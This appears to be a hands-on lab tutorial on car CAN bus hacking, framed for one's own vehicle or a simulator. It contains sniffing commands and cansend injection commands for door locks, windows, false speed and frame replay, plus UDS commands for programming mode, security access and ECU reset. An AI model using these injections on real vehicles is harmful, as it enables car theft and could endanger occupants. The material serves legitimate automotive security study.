# Car Hacking — CAN Bus — Lab

## Overview

Modern cars have 50-100+ ECUs (Electronic Control Units) communicating over CAN bus. Compromise one ECU or get physical access to the OBD-II port, and you can control critical functions. All labs against your **own vehicle or a CAN bus simulator**.

---

## 1. CAN Bus Basics

```
ECUs: Engine, Brakes, Transmission, Doors, Windows, HVAC, Radio, Airbags, etc.
Bus: Two wires — CAN High (2.5V) and CAN Low (2.5V)
Speed: 250kbps (low-speed) or 500kbps (high-speed)
Termination: 120 ohm resistors at each end
```

### CAN Frame Structure

```
ID (11 or 29 bit) | Data Length Code | Data (0-8 bytes) | CRC | ACK
```

### OBD-II Pinout

```
Pin 6: CAN High
Pin 14: CAN Low
Pin 4: Chassis Ground
Pin 5: Signal Ground
Pin 16: Battery +12V
```

---

## 2. Hardware Setup

```bash
# Options:
# CANtact — $80 (USB to CAN)
# USB2CAN — $30 (cheap alternative)
# MCP2515 + Arduino — $5 (DIY)
# OBD-II Bluetooth adapter + ELM327 — $10 (limited, slow)
```

### MCP2515 with Arduino

```cpp
#include <mcp_can.h>
#include <SPI.h>

MCP_CAN CAN(10);  // CS pin

void setup() {
    Serial.begin(115200);
    
    // Initialize at 500kbps
    if (CAN.begin(MCP_ANY, CAN_500KBPS, MCP_8MHZ) == CAN_OK) {
        Serial.println("CAN initialized");
    }
    
    CAN.setMode(MCP_NORMAL);  // or MCP_LISTENONLY (read only)
}

void loop() {
    unsigned char len = 0;
    unsigned char buf[8];
    unsigned long id;
    
    if (CAN_MSGAVAIL == CAN.checkReceive()) {
        CAN.readMsgBuf(&len, buf);
        id = CAN.getCanId();
        
        Serial.print("ID: 0x");
        Serial.print(id, HEX);
        Serial.print(" Data: ");
        for (int i = 0; i < len; i++) {
            Serial.print(buf[i], HEX);
            Serial.print(" ");
        }
        Serial.println();
    }
}
```

---

## 3. CAN Bus Reconnaissance

### Sniff all traffic

```bash
# With can-utils on Linux with a CAN interface
sudo apt install -y can-utils

# Bring up CAN interface
sudo ip link set can0 type can bitrate 500000
sudo ip link set can0 up

# Listen to all traffic
candump can0

# Filter by ID
candump can0,0x200:0xFFF

# Log to file (for replay)
candump -l can0
```

### Find functional IDs

```bash
# Record baseline traffic while doing nothing
candump can0 > idle.log &

# Now perform an action (lock doors, roll window, etc.)
# Record new traffic
candump can0 > action.log &

# Compare logs to find which IDs changed
diff idle.log action.log | grep "can0" | awk '{print $3}' | sort -u
```

### Known CAN IDs (varies by manufacturer)

```bash
# Common CAN IDs (make/model specific — reverse engineer yours)
0x130 - RPM
0x158 - Vehicle speed
0x1A0 - Steering angle
0x200 - Brake status
0x214 - Accelerator pedal
0x240 - Engine coolant
0x291 - Door locks
0x292 - Window control
0x320 - ABS
0x420 - Dashboard/Cluster
0x440 - Airbag
0x4F0 - Cruise control
0x5A0 - Transmission
```

---

## 4. CAN Bus Injection

### Send a CAN frame

```bash
# Send a single frame
cansend can0 7DF#0201050000000000

# Send periodically (for continuous control)
cangen can0 -I 0x7DF -D 0201050000000000 -L 8 -g 100
```

### Door lock attack

```bash
# Example: unlock doors (find YOUR car's specific ID/data)
cansend can0 0x291#1234567890ABCDEF

# Lock doors
cansend can0 0x291#FEDCBA0987654321
```

### Window control

```bash
# Roll down driver window
cansend can0 0x292#0001000000000000

# Roll up driver window
cansend can0 0x292#0002000000000000
```

### Inject false speed (confuse the system)

```bash
# Tell the cluster the car is going 0 km/h (when it's moving)
cansend can0 0x158#0000000000000000
```

---

## 5. Replay Attack

Record legitimate traffic during an action, then replay it to repeat the action.

```bash
# Record while pressing unlock
candump can0 > unlock.log

# Find the ID that changed
cat unlock.log | grep -v "0x420" | sort -u

# Replay the unlock frame
cansend can0 0x291#DATA_FROM_LOG

# Or replay all frames from the log
cat unlock.log | while read line; do
    ID=$(echo $line | awk '{print $3}')
    DATA=$(echo $line | awk '{print $4}')
    cansend can0 $ID#$DATA
    sleep 0.01
done
```

---

## 6. UDS (Unified Diagnostic Services) Protocol

UDS is the diagnostic protocol over CAN (ISO 14229). Used by mechanics for diagnostics, and by attackers for deeper access.

### UDS Service IDs

```
0x10 - Diagnostic Session Control (programming mode)
0x11 - ECU Reset
0x22 - Read Data By Identifier
0x27 - Security Access (unlock ECU)
0x2E - Write Data By Identifier
0x31 - Routine Control
0x34 - Request Download (write firmware)
0x35 - Request Upload (read firmware)
0x36 - Transfer Data (send firmware)
0x3E - Tester Present (keep alive)
```

### Enter programming mode

```bash
# Send diagnostic session control → programming session
cansend can0 0x7DF#0210010000000000

# If ECU responds, try security access
# Request seed (authentication challenge)
cansend can0 0x7DF#0227010000000000

# Send key (computed from seed — algorithm varies)
cansend can0 0x7DF#022702KEY_DATA_HERE
```

### Read ECU data

```bash
# Read VIN (Data Identifier 0xF190)
cansend can0 0x7DF#0322F19000000000

# Read firmware version
cansend can0 0x7DF#0322F18C00000000
```

### Reset ECU

```bash
# Hard reset
cansend can0 0x7DF#0211010000000000

# Soft reset
cansend can0 0x7DF#0211030000000000
```

---

## 7. Full Lab Script

```bash
#!/bin/bash
# Car hacking lab — CAN bus

echo "========================================="
echo "Car Hacking (CAN Bus) Lab"
echo "========================================="
echo "WARNING: Only test on your own vehicle!"
echo ""

# 1. Check for CAN hardware
echo "[1] Checking for CAN interface..."
if ip link show can0 &>/dev/null; then
    echo "  CAN interface found"
else
    echo "  No CAN interface. Simulate with virtual CAN:"
    echo "    sudo modprobe vcan"
    echo "    sudo ip link add dev vcan0 type vcan"
    echo "    sudo ip link set vcan0 up"
    echo "    Use vcan0 instead of can0 below"
fi

# 2. Set up interface
echo ""
echo "[2] Setting up CAN interface..."
sudo ip link set can0 type can bitrate 500000 2>/dev/null
sudo ip link set can0 up 2>/dev/null || echo "  Using vcan0 (simulated)"

# 3. Sniff traffic for 3 seconds
echo ""
echo "[3] Sniffing CAN traffic (3 seconds)..."
timeout 3 candump can0 2>/dev/null | head -20 || echo "  No traffic captured (simulated mode)"

# 4. Scan for active IDs
echo ""
echo "[4] Active CAN IDs:"
candump can0 2>/dev/null &
PID=$!
sleep 2
kill $PID 2>/dev/null
wait $PID 2>/dev/null

# 5. Known IDs reference
echo ""
echo "[5] Common CAN IDs (make/model specific):"
echo "  0x158 — Speed"
echo "  0x291 — Door locks"
echo "  0x292 — Windows"
echo "  0x320 — ABS"
echo "  0x420 — Dashboard cluster"
echo "  0x7DF — OBD diagnostic broadcast"

echo ""
echo "[6] UDS diagnostic services:"
echo "  Enter programming: cansend can0 7DF#0210010000000000"
echo "  Security access:   cansend can0 7DF#0227010000000000"
echo "  Read VIN:          cansend can0 7DF#0322F19000000000"
echo "  Reset ECU:         cansend can0 7DF#0211010000000000"

echo ""
echo "[+] Lab complete."
```

---

## Car Hacking Tools

| Tool | Purpose |
|---|---|
| `can-utils` | Linux CAN tools (candump, cansend, cangen) |
| `SocketCAN` | Kernel CAN subsystem |
| `ICSim` | Instrument Cluster Simulator (practice) |
| `Kayak` | CAN bus analysis GUI |
| `UDSim` | UDS protocol simulator |
| `OpenXC` | Vehicle data access platform |
| `RomRaider` | ECU tuning/reverse engineering |

---

## Car Hacking Practice Simulators

```bash
# ICSim — Instrument Cluster Simulator (practice CAN attacks)
git clone https://github.com/zombieCraig/ICSim.git
cd ICSim
make
./icsim vcan0 &
./controls vcan0 &

# Now you have a simulated car on vcan0
# Try: cansend vcan0 0x244#... to control the cluster
```

---

## Defense & Security Notes

- **CAN bus has NO authentication** — any ECU can send any message
- **Physical access = full compromise** — OBD-II port is inside the cabin
- **Modern cars** (2020+) use CAN-FD (faster) and some encryption (SecOC)
- **Gateway ECUs** separate critical from non-critical buses (engine vs. infotainment)
- **Always practice on your own vehicle with a simulator first** — real cars can be damaged
- **CAN bus injection can affect braking, steering, and airbags** — treat with extreme respect
- After this lab: buy a $5 MCP2515 module and sniff your car's remote unlock signal to understand replay attacks
